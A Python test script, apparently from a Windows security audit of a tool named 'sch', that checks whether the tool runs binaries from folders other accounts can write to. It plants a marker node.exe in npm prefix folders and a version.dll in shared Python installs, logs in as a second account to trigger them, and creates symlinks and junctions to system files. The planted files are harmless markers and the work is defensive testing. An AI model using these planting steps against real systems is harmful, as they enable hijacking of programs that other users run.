"""Does sch start a program from a folder into which other accounts may put files?"""
import os, shutil, subprocess, sys, time
from pathlib import Path
sys.argv = ["attack.py", r"C:\sch\sch.exe", "none"]
sys.path.insert(0, r"tests\windows")
import attack
from attack import *

def run_as(account, script, seconds=300):
    f = SHARED / "out" / f"{account.name}-{time.time_ns()}.ps1"
    out = f.with_suffix(".txt")
    f.write_text(f"& {{ {script} }} *> '{out}'\n", encoding="utf-8")
    start, info = c.create_string_buffer(struct.pack("<I", 104), 104), (c.c_uint64 * 3)()
    must(security.CreateProcessWithLogonW(account.name, ".", account.secret, 1, None, f'powershell -NoProfile -ExecutionPolicy Bypass -File "{f}"', 0x08000000, None, str(SHARED), start, info))
    kernel.WaitForSingleObject(info[0], seconds * 1000)
    b = out.read_bytes() if out.exists() else b""
    return b.decode("utf-16" if b[:2] == b"\xff\xfe" else "utf-8", "replace")

share()
MARKS = Path(r"C:\marks")
MARKS.mkdir()
subprocess.run(["icacls", r"C:\marks", "/grant", "*S-1-5-32-545:(OI)(CI)M"], check=True, capture_output=True)
def marks():
    out = [p.read_text().strip() for p in sorted(MARKS.iterdir())]
    for p in list(MARKS.iterdir()): p.unlink()
    return sorted(set(out))

subprocess.run(["go", "build", "-o", str(SHARED / "mark.exe"), r"try\mark.go"], check=True)
subprocess.run(["gcc", "-shared", "-o", str(SHARED / "version.dll"), r"try\version.c"], check=True)
ann, bob = Account("ann"), Account("bob")
print(run_as(ann, "whoami; Get-PSDrive -PSProvider FileSystem | Out-String"))

# 1. npm's folder for packages at the top of D:\, made by the administrator (as npm config set prefix D:\npm-global does for its owner)
for top in (r"D:\npm-global", r"C:\ProgramData\npm-global"):
    print("=====", top)
    prefix = Path(top)
    prefix.mkdir()
    node = Path(r"C:\Program Files\nodejs")
    shutil.copy(node / "npm.cmd", prefix)
    shutil.copytree(node / "node_modules/npm", prefix / "node_modules/npm")
    print(subprocess.run(["icacls", top], capture_output=True, text=True).stdout)
    print(subprocess.run(["icacls", str(prefix / "npm.cmd")], capture_output=True, text=True).stdout)
    print("bob:", run_as(bob, f"Copy-Item C:\\sch-attack\\mark.exe {top}\\node.exe; Get-Acl {top}\\node.exe | Select-Object -ExpandProperty Owner; Set-Content {top}\\npm.cmd x"))
    marks()
    for args in ("apply --dry-run", "verify"):
        text = run_as(ann, f"$env:PATH = '{top};C:\\Program Files\\nodejs;C:\\Windows\\System32;C:\\Windows'; C:\\sch-attack\\sch.exe {args}; \"exit $LASTEXITCODE\"")
        print(f"--- sch {args}:", marks())
        print("\n".join(l[:600] for l in text.splitlines() if "npm" in l.lower() or "exit" in l)[:3000])
    shutil.rmtree(prefix, ignore_errors=True)

# 2. a Python for all accounts in C:\ProgramData\miniconda3
print("===== Python")
base = Path(sys.base_prefix)
for top in (r"C:\ProgramData\miniconda3", r"D:\Python312"):
    shutil.copytree(base, top, ignore=shutil.ignore_patterns("Doc", "test", "tcl", "__pycache__"))
    print(subprocess.run(["icacls", top], capture_output=True, text=True).stdout)
    print("bob:", run_as(bob, f"Copy-Item C:\\sch-attack\\version.dll {top}\\version.dll; Get-Acl {top}\\version.dll | Select-Object -ExpandProperty Owner"))
    marks()
    print("python started by ann:", run_as(ann, f"{top}\\python.exe -c 'print(1)'"), marks())
    for path in ("C:\\Windows\\System32;C:\\Windows", f"{top};{top}\\Scripts;C:\\Windows\\System32;C:\\Windows"):
        for args in ("apply --dry-run", "verify"):
            text = run_as(ann, f"$env:PATH = '{path}'; C:\\sch-attack\\sch.exe {args}; \"exit $LASTEXITCODE\"")
            print(f"--- PATH={path} sch {args}:", marks())
            print("\n".join(l[:600] for l in text.splitlines() if "pip" in l.lower() or "python" in l.lower() or "exit" in l)[:3000])
    print(subprocess.run(["cmd", "/c", "rd", "/s", "/q", top], capture_output=True, text=True).stderr[:300])

# 3. links
print("===== links")
print(run_as(bob, r"New-Item -ItemType SymbolicLink -Path C:\Users\Public\l1 -Target C:\Windows\win.ini | Out-String; cmd /c mklink C:\Users\Public\l2 C:\Windows\win.ini; cmd /c mklink /J C:\Users\Public\l3 C:\Windows; cmd /c mklink /H C:\Users\Public\l4 C:\Windows\win.ini; whoami /priv"))
